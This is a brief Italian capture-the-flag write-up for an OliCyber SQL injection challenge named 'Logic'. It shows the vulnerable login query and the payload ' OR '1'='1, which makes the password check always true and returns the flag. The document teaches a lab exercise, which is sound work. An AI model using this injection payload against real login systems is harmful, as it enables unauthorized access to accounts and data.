# SQL Injection

## Logic

Seguire le istruzioni al sito http://web-17.challs.olicyber.it/logic. Realizzare per estrarre la flag dal database. 

La query viene eseguita inserendo l'input dell'utente dentro due apici ```'...'```:
```sql
SELECT * FROM login WHERE password = '<input>'
```

Si inserisce una condizione sempre verificata, sfruttando il fatto che l'input non è sanificato: ```' OR '1'='1```. Questo diventa:
```sql
SELECT * FROM login WHERE password = '' OR '1'='1'
```
Ottenendo la flag. 



